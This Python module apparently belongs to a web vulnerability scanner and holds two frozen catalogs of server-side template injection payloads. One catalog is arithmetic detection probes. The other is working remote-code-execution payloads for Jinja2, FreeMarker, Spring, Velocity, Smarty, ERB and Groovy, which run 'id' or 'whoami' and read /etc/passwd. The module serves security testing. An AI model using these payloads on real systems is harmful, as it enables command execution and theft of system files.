# -*- coding: utf-8 -*-
"""
Axiom-owned SSTI payload catalog (deterministic snapshot of
Aimy tools.payload_engine at waf_name=None).
Core detection logic is preserved; payload generation is the peripheral
input source that was contracted-adapted from live Aimy engine to an
Axiom-owned deterministic catalog.
Invariant: no network I/O lives in this module -- it is a pure data catalog.
"""
from __future__ import annotations

from typing import Dict, List, Optional


# ---------------------------------------------------------------------------
# Frozen SSTI payloads: (payload, extras). Aimy generate(...) waf_name=None (37 entries).
# ---------------------------------------------------------------------------
_SSTI_DETECT_FROZEN = [
    ("{{7*'7'}}", {'indicator': '7777777'}),  # payload, extras
    ('{{config}}', {'indicator': 'config'}),  # payload, extras
    ("{{'aaaa'.indexOf('b')}}", {'indicator': '-1'}),  # payload, extras
    ("{{'aaaa'.indexOf('a')}}", {'indicator': '0'}),  # payload, extras
    ('{{[0,1,2].length}}', {'indicator': '3'}),  # payload, extras
    ('${7*7}', {'indicator': '49'}),  # payload, extras
    ('#{7*7}', {'indicator': '49'}),  # payload, extras
    ('{{[].__class__}}', {'indicator': 'list'}),  # payload, extras
    ("{{'a'.upper()}}", {'indicator': 'A'}),  # payload, extras
    ('{{999999*999999}}', {'indicator': '999998000001'}),  # payload, extras
    ('{{7*7}}', {'indicator': '49'}),  # payload, extras
    ('{7*7}', {'indicator': '49'}),  # payload, extras
    ('[[7*7]]', {'indicator': '49'}),  # payload, extras
    ('<%= 7*7 %>', {'indicator': '49'}),  # payload, extras
    ('${999999*999999}', {'indicator': '999998000001'}),  # payload, extras
    ('#{999999*999999}', {'indicator': '999998000001'}),  # payload, extras
    ("{{'a'|upper}}", {'indicator': 'A'}),  # payload, extras
    ('{{7**7}}', {'indicator': '823543'}),  # payload, extras
    ('${T(java.lang.Math).random()}', {'indicator': '0.'}),  # payload, extras
    ("{{'x'|attr('upper')}}", {'indicator': 'X'}),  # payload, extras
    ("{{7*'7'}}", {'indicator': '7777777'}),  # payload, extras
    ('{{7*7}}', {'indicator': '49'}),  # payload, extras
    ('${7*7}', {'indicator': '49'}),  # payload, extras
    ('#{7*7}', {'indicator': '49'}),  # payload, extras
    ('<%= 7*7 %>', {'indicator': '49'}),  # payload, extras
    ('{{[0,1,2].length}}', {'indicator': '3'}),  # payload, extras
    ("{{'a'.upper()}}", {'indicator': 'A'}),  # payload, extras
    ('{{7**7}}', {'indicator': '823543'}),  # payload, extras
    ('${T(java.lang.Math).random()}', {'indicator': '0.'}),  # payload, extras
    ('{{7*7}}', {'indicator': '49'}),  # payload, extras
    ('<%= 7*7 %>', {'indicator': '49'}),  # payload, extras
    ('{{7*7}}', {'indicator': '49'}),  # payload, extras
    ('${7*7}', {'indicator': '49'}),  # payload, extras
    ('#{7*7}', {'indicator': '49'}),  # payload, extras
    ("{{'a'.upper()}}", {'indicator': 'A'}),  # payload, extras
    ('{{7**7}}', {'indicator': '823543'}),  # payload, extras
    ('[[7*7]]', {'indicator': '49'}),  # payload, extras
]  # type: List[Tuple[str, dict]]


# ---------------------------------------------------------------------------
# Frozen SSTI payloads: (payload, extras). Aimy generate(...) waf_name=None (46 entries).
# ---------------------------------------------------------------------------
_SSTI_BLIND_FROZEN = [
    ("{{ cycler.__init__.__globals__.os.popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{ lipsum.__globals__.os.popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{ namespace.__init__.__globals__.os.popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{ config.__class__.__init__.__globals__.os.popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{ ''.__class__.__mro__[1].__subclasses__() }}", {'indicator': 'subclasses'}),  # payload, extras
    ("{{ ''.__class__.__mro__[2].__subclasses__() }}", {'indicator': 'subclasses'}),  # payload, extras
    ("{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{ get_flashed_messages.__globals__.__builtins__.open('/etc/passwd').read() }}", {'indicator': 'root:'}),  # payload, extras
    ("{{ ''.__class__.__mro__[1].__subclasses__()[999].__init__.__globals__['os'].popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{ cycler.__init__.__globals__.os.popen('whoami').read() }}", {'indicator': None}),  # payload, extras
    ("{{ url_for.__globals__.os.popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ('{{[].__class__.__base__.__subclasses__()}}', {'indicator': 'subclasses'}),  # payload, extras
    ("{{['id']|filter('system')|join(',')}}", {'indicator': 'uid='}),  # payload, extras
    ("{{['id']|map('system')|join}}", {'indicator': 'uid='}),  # payload, extras
    ("{%print('x')%}", {'indicator': 'x'}),  # payload, extras
    ('${7*7}', {'indicator': '49'}),  # payload, extras
    ("${'freemarker.template.utility.Execute'?new()('id')}", {'indicator': 'uid='}),  # payload, extras
    ("${'freemarker.template.utility.Execute'?new()('whoami')}", {'indicator': None}),  # payload, extras
    ("${T(java.lang.Runtime).getRuntime().exec('id')}", {'indicator': 'uid='}),  # payload, extras
    ("${script['java'].newInstance('java.lang.Runtime').exec('id')}", {'indicator': 'uid='}),  # payload, extras
    ("#set($x=$rt.getClass().forName('java.lang.Runtime').getRuntime().exec('id'))", {'indicator': 'uid='}),  # payload, extras
    ("{system('id')}", {'indicator': 'uid='}),  # payload, extras
    ("{system('cat /etc/passwd')}", {'indicator': 'root:'}),  # payload, extras
    ("${__import__('os').popen('id').read()}", {'indicator': 'uid='}),  # payload, extras
    ('<%= system("id") %>', {'indicator': 'uid='}),  # payload, extras
    ("${groovy:Runtime.getRuntime().exec('id')}", {'indicator': 'uid='}),  # payload, extras
    ("${'a'.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}", {'indicator': 'uid='}),  # payload, extras
    ('${"".getClass().forName("java.lang.Runtime").getRuntime().exec("id")}', {'indicator': 'uid='}),  # payload, extras
    ("{{ cycler.__init__.__globals__.os.popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{ lipsum.__globals__.os.popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{ config.__class__.__init__.__globals__.os.popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{['id']|filter('system')|join(',')}}", {'indicator': 'uid='}),  # payload, extras
    ("{{['id']|map('system')|join}}", {'indicator': 'uid='}),  # payload, extras
    ("${'freemarker.template.utility.Execute'?new()('id')}", {'indicator': 'uid='}),  # payload, extras
    ("${T(java.lang.Runtime).getRuntime().exec('id')}", {'indicator': 'uid='}),  # payload, extras
    ("#set($x=$rt.getClass().forName('java.lang.Runtime').getRuntime().exec('id'))", {'indicator': 'uid='}),  # payload, extras
    ("{system('id')}", {'indicator': 'uid='}),  # payload, extras
    ("${__import__('os').popen('id').read()}", {'indicator': 'uid='}),  # payload, extras
    ('<%= system(\\"id\\") %>', {'indicator': 'uid='}),  # payload, extras
    ("${groovy:Runtime.getRuntime().exec('id')}", {'indicator': 'uid='}),  # payload, extras
    ("{{ cycler.__init__.__globals__.os.popen('id').read() }}", {'indicator': 'uid='}),  # payload, extras
    ("{{['id']|filter('system')|join(',')}}", {'indicator': 'uid='}),  # payload, extras
    ("${'freemarker.template.utility.Execute'?new()('id')}", {'indicator': 'uid='}),  # payload, extras
    ("<%= system('id') %>", {'indicator': 'uid='}),  # payload, extras
]  # type: List[Tuple[str, dict]]

def generate_ssti_detect(waf_name: Optional[str] = None) -> List[Dict[str, object]]:
    """Deterministic SSTI payloads. Aimy generate(...) waf_name=None (37 entries). Frozen catalog."""
    del waf_name  # catalog frozen at waf_name=None (parity with Aimy default)
    results: List[Dict[str, object]] = []
    for payload, extras in _SSTI_DETECT_FROZEN:
        entry: Dict[str, object] = {"payload": payload}
        entry.update(extras)
        results.append(entry)
    return results


def generate_ssti_blind(waf_name: Optional[str] = None) -> List[Dict[str, object]]:
    """Deterministic SSTI payloads. Aimy generate(...) waf_name=None (46 entries). Frozen catalog."""
    del waf_name  # catalog frozen at waf_name=None (parity with Aimy default)
    results: List[Dict[str, object]] = []
    for payload, extras in _SSTI_BLIND_FROZEN:
        entry: Dict[str, object] = {"payload": payload}
        entry.update(extras)
        results.append(entry)
    return results


